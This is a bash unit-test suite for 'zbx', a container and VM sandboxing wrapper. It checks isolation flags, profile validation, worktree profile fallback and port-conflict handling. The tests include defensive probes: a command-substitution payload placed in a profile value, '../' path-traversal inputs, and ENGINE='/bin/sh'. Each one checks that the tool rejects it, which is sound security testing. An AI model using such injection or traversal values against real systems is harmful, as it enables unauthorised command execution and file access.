#!/usr/bin/env bash
set -euo pipefail

# Zero-dep unit tests for bin/zbx using a stub podman binary and temp git repos.

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
ZBX="$ROOT/bin/zbx"
TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

PASS=0
FAIL=0

ok() {
  PASS=$((PASS + 1))
  printf '  [PASS] %s\n' "$1"
}

fail() {
  FAIL=$((FAIL + 1))
  printf '  [FAIL] %s\n' "$1" >&2
}

assert_contains() {
  local haystack="$1"
  local needle="$2"
  local label="$3"
  if printf '%s' "$haystack" | grep -qF -- "$needle"; then
    ok "$label"
  else
    fail "$label (missing: $needle)"
    printf -- '--- output ---\n%s\n--------------\n' "$haystack" >&2
  fi
}

assert_not_contains() {
  local haystack="$1"
  local needle="$2"
  local label="$3"
  if printf '%s' "$haystack" | grep -qF -- "$needle"; then
    fail "$label (unexpected: $needle)"
    printf -- '--- output ---\n%s\n--------------\n' "$haystack" >&2
  else
    ok "$label"
  fi
}

# Create stub podman
STUB="$TMP/podman-stub"
cat > "$STUB" <<'EOF'
#!/usr/bin/env bash
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "container" && "$2" == "exists" ]]; then
  exit 1
fi
if [[ "$1" == "image" && "$2" == "exists" ]]; then
  exit 0
fi
echo "STUB: $*"
EOF
chmod +x "$STUB"

# Create sample git repo detected as vp
REPO="$TMP/demo-vp"
mkdir -p "$REPO"
cat > "$REPO/package.json" <<'EOF'
{
  "name": "demo-vp",
  "devDependencies": { "vite-plus": "1.12.0" }
}
EOF
git -C "$REPO" init -q
git -C "$REPO" config user.email test@example.com
git -C "$REPO" config user.name Test
git -C "$REPO" add package.json
git -C "$REPO" commit -q -m init

# Test 1: bash syntax check
if bash -n "$ZBX"; then
  ok "bash -n syntax check passes"
else
  fail "bash -n syntax check failed"
fi

# Test 2: dry-run auto-detects vp and enforces isolation invariants
OUT="$(cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT" "--cap-drop=ALL" "enforces --cap-drop=ALL"
assert_contains "$OUT" "--security-opt=no-new-privileges" "enforces no-new-privileges"
assert_contains "$OUT" "--pids-limit=512" "enforces pids-limit"
assert_contains "$OUT" "localhost/dev-vp:latest" "auto-detects dev-vp image"
assert_contains "$OUT" "CI=true vp i" "auto-detects vp install"
assert_contains "$OUT" "vp run dev" "auto-detects vp dev"
assert_contains "$OUT" "-name node_modules" "sync preserves node_modules"
assert_not_contains "$OUT" " -v " "never emits -v host mount"
assert_not_contains "$OUT" "--mount" "never emits --mount"
assert_not_contains "$OUT" "SSH_AUTH_SOCK" "never forwards SSH_AUTH_SOCK"

# Test 3: host profile overrides settings and refuses command injection
mkdir -p "$TMP/cfg/repos"
cat > "$TMP/cfg/repos/demo-vp.env" <<'EOF'
IMAGE="localhost/dev-vp:latest"
MEMORY="6g"
PORTS="5733 13773"
PRESERVE=".t3"
DEV_CMD="T3CODE_DEV_WEB_HOST=0.0.0.0 vp run dev"
EOF
OUT="$(cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT" "--memory 6g" "applies profile MEMORY"
assert_contains "$OUT" "127.0.0.1:5733:5733" "binds port 5733 to loopback"
assert_contains "$OUT" "127.0.0.1:13773:13773" "binds port 13773 to loopback"
assert_contains "$OUT" "/work/.t3" "preserves profile PRESERVE path"
assert_contains "$OUT" "T3CODE_DEV_WEB_HOST=0.0.0.0 vp run dev" "applies profile DEV_CMD"

# Test 4: unknown profile key rejected cleanly
cat > "$TMP/cfg/repos/demo-vp.env" <<'EOF'
EVIL_KEY=$(touch /tmp/pwned)
EOF
if (cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run >/dev/null 2>&1); then
  fail "unknown profile key should fail"
else
  ok "rejects unknown profile keys without executing"
fi
if [[ -e /tmp/pwned ]]; then
  rm -f /tmp/pwned
  fail "profile value executed!"
else
  ok "no command injection from profile value"
fi

# Test 5: profile validation blocks path traversal in PRESERVE
cat > "$TMP/cfg/repos/demo-vp.env" <<'EOF'
PRESERVE="../etc"
EOF
if (cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run >/dev/null 2>&1); then
  fail "PRESERVE traversal should fail"
else
  ok "rejects '..' in PRESERVE"
fi

# Test 6: real --keep-deps clean script preserves nested node_modules and .t3 (even when empty) while removing stale files
DEST="$TMP/fakework"
mkdir -p "$DEST/apps/web/src" "$DEST/apps/web/node_modules/pkg" "$DEST/apps/deleted/src" "$DEST/.t3" "$DEST/.cache-empty"
touch "$DEST/apps/web/src/old.ts" "$DEST/apps/web/node_modules/pkg/index.js" "$DEST/apps/deleted/src/bye.ts" "$DEST/.t3/state.sqlite"
sed '$d' "$ZBX" > "$TMP/zbx_lib.sh"
CLEAN_CMD="$(bash -c "
  source '$TMP/zbx_lib.sh'
  build_clean_script '$DEST' 1 '.t3' '.cache-empty'
" 2>/dev/null || true)"
if [[ -n "$CLEAN_CMD" ]]; then
  sh -c "$CLEAN_CMD"
  if [[ -f "$DEST/apps/web/node_modules/pkg/index.js" && -f "$DEST/.t3/state.sqlite" && -d "$DEST/.cache-empty" && ! -e "$DEST/apps/web/src/old.ts" && ! -d "$DEST/apps/deleted" ]]; then
    ok "build_clean_script preserves nested node_modules, .t3, and empty preserved dirs while deleting stale files"
  else
    fail "build_clean_script produced wrong directory state"
  fi
else
  fail "failed to generate build_clean_script"
fi

# Test 7: bun/pnpm detection
REPO_PNPM="$TMP/demo-pnpm"
mkdir -p "$REPO_PNPM"
touch "$REPO_PNPM/pnpm-lock.yaml"
echo '{}' > "$REPO_PNPM/package.json"
git -C "$REPO_PNPM" init -q
git -C "$REPO_PNPM" config user.email test@example.com
git -C "$REPO_PNPM" config user.name Test
git -C "$REPO_PNPM" add .
git -C "$REPO_PNPM" commit -q -m init
OUT_PNPM="$(cd "$REPO_PNPM" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT_PNPM" "localhost/dev-js:latest" "auto-detects dev-js for pnpm"
assert_contains "$OUT_PNPM" "pnpm install --frozen-lockfile" "auto-detects pnpm install"

# Test 8: Docker engine mode uses docker CLI and container/image inspect
DOCKER_STUB="$TMP/docker-stub"
cat > "$DOCKER_STUB" <<'EOF'
#!/usr/bin/env bash
echo "DOCKER: $*" >> "$DOCKER_LOG"
if [[ "$1" == "image" && "$2" == "inspect" ]]; then
  exit 0
fi
if [[ "$1" == "container" && "$2" == "inspect" ]]; then
  exit 1
fi
if [[ "$1" == "info" ]]; then
  echo "server: 28.0.0"
  exit 0
fi
if [[ "$1" == "--version" ]]; then
  echo "Docker version 28.0.0"
  exit 0
fi
exit 0
EOF
chmod +x "$DOCKER_STUB"

OUT_DOCKER="$(cd "$REPO_PNPM" && ZBX_ENGINE=docker ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT_DOCKER" "+ docker run -d" "ZBX_ENGINE=docker emits docker commands"
assert_not_contains "$OUT_DOCKER" "+ podman " "ZBX_ENGINE=docker never emits podman"

: > "$TMP/docker.log"
DOCKER_LOG="$TMP/docker.log" ZBX_ENGINE="$DOCKER_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" doctor >/dev/null
DLOG="$(cat "$TMP/docker.log")"
assert_contains "$DLOG" "image inspect localhost/dev-base:latest" "docker doctor uses image inspect"
assert_not_contains "$DLOG" "machine list" "docker doctor skips podman machine list"

# Test 9: invoking zbx through a symlink still resolves the repo's images/ directory
mkdir -p "$TMP/bin"
ln -sf "$ZBX" "$TMP/bin/zbx"
OUT_SYM="$(ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" "$TMP/bin/zbx" images build vp --dry-run)"
assert_contains "$OUT_SYM" "$ROOT/images/Containerfile.vp" "symlinked zbx resolves real images dir"
OUT_SYM_DOC="$(ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" "$TMP/bin/zbx" doctor)"
assert_contains "$OUT_SYM_DOC" "images dir: $ROOT/images" "symlinked zbx doctor reports real images dir"

# Test 10: relative symlink also resolves the repo's images/ directory
mkdir -p "$TMP/relbin"
python3 -c 'import os, sys; target = os.path.realpath(sys.argv[1]); link_dir = os.path.realpath(sys.argv[2]); os.symlink(os.path.relpath(target, link_dir), os.path.join(link_dir, "zbx"))' "$ZBX" "$TMP/relbin"
OUT_REL="$(ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" "$TMP/relbin/zbx" images build base --dry-run)"
assert_contains "$OUT_REL" "$ROOT/images/Containerfile.base" "relative symlink resolves real images dir"

# Test 11: port conflict reports owning container and skips run
CONFLICT_STUB="$TMP/podman-conflict"
cat > "$CONFLICT_STUB" <<'EOF'
#!/usr/bin/env bash
echo "CMD: $*" >> "$CONFLICT_LOG"
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "image" && "$2" == "exists" ]]; then
  exit 0
fi
if [[ "$1" == "container" && "$2" == "exists" ]]; then
  if [[ "${STUB_EXISTS:-0}" == "1" ]]; then
    exit 0
  fi
  exit 1
fi
if [[ "$1" == "inspect" ]]; then
  echo "false"
  exit 0
fi
if [[ "$1" == "ps" ]]; then
  printf 'sbx-aide-dev\t127.0.0.1:5733->5733/tcp\n'
  printf 'other-app\t127.0.0.1:15733->5733/tcp\n'
  exit 0
fi
if [[ "$1" == "run" ]]; then
  echo "run failed" >&2
  exit 125
fi
exit 0
EOF
chmod +x "$CONFLICT_STUB"

: > "$TMP/conflict.log"
if OUT_C="$(cd "$REPO" && CONFLICT_LOG="$TMP/conflict.log" ZBX_ENGINE="$CONFLICT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 2>&1)"; then
  fail "port conflict should fail"
else
  assert_contains "$OUT_C" "port 5733 is already used by running container 'sbx-aide-dev'" "reports exact conflicting container"
  assert_contains "$OUT_C" "podman-conflict stop sbx-aide-dev" "suggests stop command for conflicting container"
  CLOG="$(cat "$TMP/conflict.log")"
  assert_not_contains "$CLOG" "CMD: run " "does not attempt run when port is taken"
fi

# Test 12: existing stopped/Created container also fails cleanly before start
: > "$TMP/conflict.log"
if OUT_E="$(cd "$REPO" && STUB_EXISTS=1 CONFLICT_LOG="$TMP/conflict.log" ZBX_ENGINE="$CONFLICT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 2>&1)"; then
  fail "port conflict on existing container should fail"
else
  assert_contains "$OUT_E" "sbx-aide-dev" "reports conflict before restarting stopped container"
  CLOG_E="$(cat "$TMP/conflict.log")"
  assert_not_contains "$CLOG_E" "CMD: start " "does not attempt start when port is taken"
fi

# Test 13: failed run cleans up half-created container
RACE_STUB="$TMP/podman-race"
cat > "$RACE_STUB" <<'EOF'
#!/usr/bin/env bash
echo "CMD: $*" >> "$RACE_LOG"
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "image" && "$2" == "exists" ]]; then
  exit 0
fi
if [[ "$1" == "container" && "$2" == "exists" ]]; then
  if [[ -f "$RACE_CREATED" ]]; then
    exit 0
  fi
  exit 1
fi
if [[ "$1" == "inspect" ]]; then
  echo "false"
  exit 0
fi
if [[ "$1" == "ps" ]]; then
  exit 0
fi
if [[ "$1" == "run" ]]; then
  touch "$RACE_CREATED"
  exit 125
fi
if [[ "$1" == "rm" ]]; then
  rm -f "$RACE_CREATED"
  exit 0
fi
exit 0
EOF
chmod +x "$RACE_STUB"

: > "$TMP/race.log"
rm -f "$TMP/race.created"
if (cd "$REPO" && RACE_LOG="$TMP/race.log" RACE_CREATED="$TMP/race.created" ZBX_ENGINE="$RACE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 59999 >/dev/null 2>&1); then
  fail "failed run should exit non-zero"
else
  RLOG="$(cat "$TMP/race.log")"
  assert_contains "$RLOG" "CMD: rm -f zbx-demo-vp" "cleans up half-created container on run failure"
fi

# Test 14: 15733 does not falsely conflict with 5733
OUT_OK="$(cd "$REPO" && CONFLICT_LOG="$TMP/conflict.log" ZBX_ENGINE="$CONFLICT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 15733 2>&1 || true)"
assert_not_contains "$OUT_OK" "sbx-aide-dev" "does not confuse port 15733 with 5733"

# Test 15: Tart engine via ENGINE profile key (dry-run invariants)
TART_CFG="$TMP/tartcfg"
mkdir -p "$TART_CFG/repos"
cat > "$TART_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:latest"
MEMORY="6g"
CPUS="4"
BUILD_CMD="vp run dist:desktop:artifact"
EOF
OUT_TART="$(cd "$REPO" && ZBX_CONFIG_DIR="$TART_CFG" bash "$ZBX" build --dry-run)"
assert_contains "$OUT_TART" "+ tart clone ghcr.io/cirruslabs/macos-sequoia-base:latest zbx-demo-vp" "tart clones base VM image"
assert_contains "$OUT_TART" "+ tart set zbx-demo-vp --cpu 4 --memory 6144" "tart converts 6g memory to 6144 MB"
assert_contains "$OUT_TART" "--no-graphics --no-audio --no-usb-accessories --no-clipboard zbx-demo-vp" "tart runs headless with restricted devices"
assert_contains "$OUT_TART" "\$HOME/work" "tart defaults workspace inside guest HOME"
assert_not_contains "$OUT_TART" "--dir" "tart never mounts host directories"
assert_not_contains "$OUT_TART" "--cap-drop" "tart skips container-only cap-drop"
assert_not_contains "$OUT_TART" " -v " "tart never emits -v"

# Test 16: Tart rejects unsupported container-only flags and missing macOS image
for bad_args in "--network none" "--ro" "-p 3000"; do
  # shellcheck disable=SC2086
  if (cd "$REPO" && ZBX_ENGINE=tart ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image macos-base $bad_args >/dev/null 2>&1); then
    fail "tart should reject: $bad_args"
  else
    ok "tart rejects unsupported flag: $bad_args"
  fi
done
if (cd "$REPO" && ZBX_ENGINE=tart ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" dev --dry-run >/dev/null 2>&1); then
  fail "tart should reject implicit Linux container image"
else
  ok "tart rejects implicit localhost/dev-* image"
fi

# Test 17: Invalid ENGINE profile key is rejected
BAD_ENG_CFG="$TMP/badengcfg"
mkdir -p "$BAD_ENG_CFG/repos"
cat > "$BAD_ENG_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="/bin/sh"
EOF
if (cd "$REPO" && ZBX_CONFIG_DIR="$BAD_ENG_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "invalid profile ENGINE should fail"
else
  ok "rejects non-allowlisted ENGINE in profile"
fi

# Test 18: Tart stub exercises live lifecycle (up, doctor, status, pull, down)
TART_STUB="$TMP/tart-stub"
cat > "$TART_STUB" <<'EOF'
#!/usr/bin/env bash
echo "TART: $*" >> "$TART_LOG"
case "$1" in
  --version)
    echo "2.43.0"
    ;;
  list)
    if [[ "$*" == *"--format json"* ]]; then
      if [[ -f "$TART_RUNNING" ]]; then
        echo '[{"Name":"zbx-demo-vp","Running":true,"State":"running","Source":"local"}]'
      elif [[ -f "$TART_EXISTS" ]]; then
        echo '[{"Name":"zbx-demo-vp","Running":false,"State":"stopped","Source":"local"}]'
      else
        echo '[]'
      fi
    elif [[ "$*" == *"-q"* ]]; then
      [[ -f "$TART_EXISTS" ]] && echo "zbx-demo-vp"
    else
      echo "Source Name Disk Size State"
      if [[ -f "$TART_RUNNING" ]]; then
        echo "local  zbx-demo-vp  50  10  running"
      elif [[ -f "$TART_EXISTS" ]]; then
        echo "local  zbx-demo-vp  50  10  stopped"
      fi
    fi
    ;;
  clone)
    touch "$TART_EXISTS"
    ;;
  set)
    ;;
  run)
    touch "$TART_RUNNING"
    sleep 10
    ;;
  exec)
    shift
    if [[ "$1" == "-i" ]]; then
      shift
    fi
    shift # vm name
    if [[ "$1" == "true" ]]; then
      [[ -f "$TART_RUNNING" ]] && exit 0 || exit 1
    fi
    if [[ "$1" == "sh" && "$2" == "-c" ]]; then
      HOME="$TART_GUEST_HOME" sh -c "$3" "${@:4}"
      exit $?
    fi
    ;;
  stop)
    rm -f "$TART_RUNNING"
    ;;
  delete)
    rm -f "$TART_EXISTS" "$TART_RUNNING"
    ;;
esac
EOF
chmod +x "$TART_STUB"

: > "$TMP/tart.log"
mkdir -p "$TMP/tart-guest-home/work/release"
printf 'fake-dmg-bytes' > "$TMP/tart-guest-home/work/release/aide.dmg"
touch "$TMP/tart-exists" "$TMP/tart-running"

OUT_TDOC="$(TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" doctor)"
assert_contains "$OUT_TDOC" "engine: tart" "tart doctor reports tart engine"
assert_contains "$OUT_TDOC" "--- vms ---" "tart doctor lists VMs"

OUT_TSTATUS="$(TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" status)"
assert_contains "$OUT_TSTATUS" "zbx-demo-vp" "tart status shows zbx VM"

OUT_PULL="$(cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull release/aide.dmg "$TMP/pulled.dmg")"
if [[ "$(cat "$TMP/pulled.dmg")" == "fake-dmg-bytes" ]]; then
  ok "zbx pull copies file out of tart guest"
else
  fail "zbx pull produced wrong output"
fi

if (cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull ../secret "$TMP/nope" >/dev/null 2>&1); then
  fail "zbx pull should reject '..' traversal"
else
  ok "zbx pull rejects '..' traversal"
fi

if (cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull release/missing.dmg "$TMP/missing.dmg" >/dev/null 2>&1); then
  fail "zbx pull should fail on missing remote file"
else
  if [[ ! -e "$TMP/missing.dmg" ]]; then
    ok "zbx pull leaves no empty file when remote file is missing"
  else
    fail "zbx pull left behind empty file on failure"
  fi
fi

(cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" down >/dev/null)
TLOG="$(cat "$TMP/tart.log")"
assert_contains "$TLOG" "TART: stop zbx-demo-vp" "tart down stops VM"
assert_contains "$TLOG" "TART: delete zbx-demo-vp" "tart down deletes VM"

# Test 19: Tart exits early if VM process dies during boot
TART_FAIL_STUB="$TMP/tart-fail-stub"
cat > "$TART_FAIL_STUB" <<'EOF'
#!/usr/bin/env bash
case "$1" in
  list)
    [[ "$*" == *"-q"* ]] && exit 0
    echo '[]'
    ;;
  clone|set)
    exit 0
    ;;
  run)
    echo "boom: VM limit reached" >&2
    exit 1
    ;;
  exec)
    exit 1
    ;;
esac
EOF
chmod +x "$TART_FAIL_STUB"
if OUT_TFAIL="$(cd "$REPO" && ZBX_TART_BOOT_TIMEOUT=10 HOME="$TMP/fakehome" ZBX_ENGINE="$TART_FAIL_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image macos-base 2>&1)"; then
  fail "tart up should fail when VM exits during boot"
else
  assert_contains "$OUT_TFAIL" "boom: VM limit reached" "tart up surfaces boot log when VM exits early"
fi

# Test 20: zbx clean script works with ~/work guest path
DEST_TILDE="$TMP/tildehome/work"
mkdir -p "$DEST_TILDE/src" "$DEST_TILDE/node_modules/pkg" "$DEST_TILDE/.t3"
touch "$DEST_TILDE/src/stale.ts" "$DEST_TILDE/node_modules/pkg/index.js" "$DEST_TILDE/.t3/db"
sed '$d' "$ZBX" > "$TMP/zbx-lib.sh"
CLEAN_TILDE="$(bash -c "
  source '$TMP/zbx-lib.sh'
  build_clean_script '~/work' 1 '.t3'
")" || true
if [[ -n "$CLEAN_TILDE" ]]; then
  HOME="$TMP/tildehome" sh -c "$CLEAN_TILDE"
  if [[ -f "$DEST_TILDE/node_modules/pkg/index.js" && -f "$DEST_TILDE/.t3/db" && ! -e "$DEST_TILDE/src/stale.ts" ]]; then
    ok "build_clean_script handles ~/work guest paths safely"
  else
    fail "build_clean_script produced wrong state for ~/work"
  fi
else
  fail "failed to generate ~/work clean script"
fi

# Test 21: Worktree gets its own box name while falling back to main repo profile (notice on stderr only)
WT_DIR="$TMP/demo-vp-wt"
git -C "$REPO" worktree add -q -b feat-wt "$WT_DIR"
WT_CFG="$TMP/wtcfg"
mkdir -p "$WT_CFG/repos"
cat > "$WT_CFG/repos/demo-vp.env" <<'EOF'
IMAGE="localhost/dev-vp:latest"
MEMORY="6g"
PORTS="5733 13773"
PRESERVE=".t3"
DEST="/work-main"
DEV_CMD="WT_MAIN_PROFILE=1 vp run dev"
EOF

(cd "$WT_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" dev --dry-run >"$TMP/wt.out" 2>"$TMP/wt.err")
WT_OUT="$(cat "$TMP/wt.out")"
WT_ERR="$(cat "$TMP/wt.err")"
assert_contains "$WT_OUT" "--name zbx-demo-vp-wt" "worktree gets its own container name"
assert_contains "$WT_OUT" "--hostname demo-vp-wt" "worktree gets its own hostname"
assert_contains "$WT_OUT" "--memory 6g" "worktree falls back to main repo MEMORY"
assert_contains "$WT_OUT" "127.0.0.1:5733:5733" "worktree falls back to main repo PORTS (5733)"
assert_contains "$WT_OUT" "127.0.0.1:13773:13773" "worktree falls back to main repo PORTS (13773)"
assert_contains "$WT_OUT" "/work-main/.t3" "worktree falls back to main repo DEST and PRESERVE"
assert_contains "$WT_OUT" "WT_MAIN_PROFILE=1 vp run dev" "worktree falls back to main repo DEV_CMD"
assert_contains "$WT_ERR" "zbx: using main repo profile 'demo-vp' for worktree box 'demo-vp-wt'" "worktree fallback notice is written to stderr"
assert_not_contains "$WT_OUT" "using main repo profile" "worktree fallback notice does not pollute stdout"

# Verify other repo-box commands also honor worktree fallback (exec, sync, pull, shell, down)
(cd "$WT_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" exec --dry-run true >"$TMP/wt-exec.out" 2>"$TMP/wt-exec.err")
assert_contains "$(cat "$TMP/wt-exec.out")" "-w /work-main zbx-demo-vp-wt" "zbx exec uses worktree box name and main repo DEST"
assert_contains "$(cat "$TMP/wt-exec.err")" "zbx: using main repo profile 'demo-vp' for worktree box 'demo-vp-wt'" "zbx exec writes fallback notice to stderr"

(cd "$WT_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" shell --dry-run >"$TMP/wt-shell.out" 2>"$TMP/wt-shell.err")
assert_contains "$(cat "$TMP/wt-shell.out")" "-w /work-main zbx-demo-vp-wt" "zbx shell uses worktree box name and main repo DEST"

(cd "$WT_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" pull --dry-run release/app.dmg "$TMP/out.dmg" >"$TMP/wt-pull.out" 2>"$TMP/wt-pull.err")
assert_contains "$(cat "$TMP/wt-pull.out")" "/work-main/release/app.dmg" "zbx pull uses main repo DEST in worktree"

(cd "$TMP" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" sync --repo "$WT_DIR" --keep-deps --dry-run >"$TMP/wt-sync.out" 2>"$TMP/wt-sync.err")
assert_contains "$(cat "$TMP/wt-sync.out")" "/work-main/.t3" "zbx sync --repo uses main repo DEST and PRESERVE for worktree"
assert_contains "$(cat "$TMP/wt-sync.out")" "zbx-demo-vp-wt" "zbx sync --repo targets worktree box name"
assert_contains "$(cat "$TMP/wt-sync.err")" "zbx: using main repo profile 'demo-vp' for worktree box 'demo-vp-wt'" "zbx sync writes fallback notice to stderr"
assert_not_contains "$(cat "$TMP/wt-sync.out")" "using main repo profile" "zbx sync keeps stdout clean"

(cd "$WT_DIR" && ZBX_CONFIG_DIR="$TART_CFG" bash "$ZBX" down --dry-run >"$TMP/wt-down.out" 2>"$TMP/wt-down.err")
assert_contains "$(cat "$TMP/wt-down.out")" "+ tart stop zbx-demo-vp-wt" "zbx down uses main repo ENGINE=tart for worktree box"
assert_contains "$(cat "$TMP/wt-down.out")" "+ tart delete zbx-demo-vp-wt" "zbx down deletes worktree Tart VM"

# Verify PROF_SOURCE_FILE and PROF_LOADED_NAME tracking
PROF_META="$(bash -c "
  ZBX_CONFIG_DIR='$WT_CFG'
  source '$TMP/zbx-lib.sh'
  load_profile_for_box 'demo-vp-wt' '$WT_DIR' 0 2>/dev/null
  printf '%s|%s\n' \"\$PROF_LOADED_NAME\" \"\$PROF_SOURCE_FILE\"
")"
if [[ "$PROF_META" == "demo-vp|${WT_CFG}/repos/demo-vp.env" ]]; then
  ok "PROF_LOADED_NAME and PROF_SOURCE_FILE track fallback profile"
else
  fail "PROF_LOADED_NAME/PROF_SOURCE_FILE mismatch: $PROF_META"
fi

# Test 22: Worktree-specific profile takes precedence over main repo profile
cat > "$WT_CFG/repos/demo-vp-wt.env" <<'EOF'
IMAGE="localhost/dev-vp:latest"
MEMORY="2g"
PORTS="9999"
DEV_CMD="WT_OWN_PROFILE=1 vp run dev"
EOF

(cd "$WT_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" dev --dry-run >"$TMP/wt-own.out" 2>"$TMP/wt-own.err")
WT_OWN_OUT="$(cat "$TMP/wt-own.out")"
WT_OWN_ERR="$(cat "$TMP/wt-own.err")"
assert_contains "$WT_OWN_OUT" "--name zbx-demo-vp-wt" "worktree-specific profile keeps worktree box name"
assert_contains "$WT_OWN_OUT" "--memory 2g" "worktree-specific profile overrides main repo MEMORY"
assert_contains "$WT_OWN_OUT" "127.0.0.1:9999:9999" "worktree-specific profile overrides main repo PORTS"
assert_contains "$WT_OWN_OUT" "WT_OWN_PROFILE=1 vp run dev" "worktree-specific profile overrides main repo DEV_CMD"
assert_not_contains "$WT_OWN_OUT" "--memory 6g" "worktree-specific profile does not leak main repo MEMORY"
assert_not_contains "$WT_OWN_ERR" "using main repo profile" "worktree-specific profile emits no fallback notice"

# Test 23: Explicit --name <custom> does NOT fall back to main repo profile
rm -f "$WT_CFG/repos/demo-vp-wt.env"
(cd "$WT_DIR" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$WT_CFG" bash "$ZBX" dev --name custom-box --dry-run >"$TMP/wt-exp.out" 2>"$TMP/wt-exp.err")
WT_EXP_OUT="$(cat "$TMP/wt-exp.out")"
WT_EXP_ERR="$(cat "$TMP/wt-exp.err")"
assert_contains "$WT_EXP_OUT" "--name zbx-custom-box" "explicit --name uses custom box name"
assert_contains "$WT_EXP_OUT" "--memory 4g" "explicit --name keeps default memory when custom profile is absent"
assert_not_contains "$WT_EXP_OUT" "--memory 6g" "explicit --name does not fall back to main repo MEMORY"
assert_not_contains "$WT_EXP_OUT" "127.0.0.1:5733:5733" "explicit --name does not fall back to main repo PORTS"
assert_not_contains "$WT_EXP_OUT" "WT_MAIN_PROFILE=1" "explicit --name does not fall back to main repo DEV_CMD"
assert_not_contains "$WT_EXP_ERR" "using main repo profile" "explicit --name emits no fallback notice"

# Test 24: Bare repo worktree strips .git suffix; invalid/non-git dirs return non-zero without aborting
BARE_REPO="$TMP/bare-app.git"
BARE_WT="$TMP/bare-app-wt"
git clone --bare -q "$REPO" "$BARE_REPO"
git -C "$BARE_REPO" worktree add -q -b bare-wt "$BARE_WT"
BARE_CFG="$TMP/barecfg"
mkdir -p "$BARE_CFG/repos"
cat > "$BARE_CFG/repos/bare-app.env" <<'EOF'
MEMORY="5g"
EOF

(cd "$BARE_WT" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$BARE_CFG" bash "$ZBX" up --dry-run >"$TMP/bare.out" 2>"$TMP/bare.err")
assert_contains "$(cat "$TMP/bare.out")" "--name zbx-bare-app-wt" "bare repo worktree gets unique box name"
assert_contains "$(cat "$TMP/bare.out")" "--memory 5g" "bare repo worktree resolves bare-app.git to bare-app profile"
assert_contains "$(cat "$TMP/bare.err")" "zbx: using main repo profile 'bare-app' for worktree box 'bare-app-wt'" "bare repo worktree writes fallback notice to stderr"
assert_not_contains "$(cat "$TMP/bare.out")" "using main repo profile" "bare repo worktree keeps stdout clean"

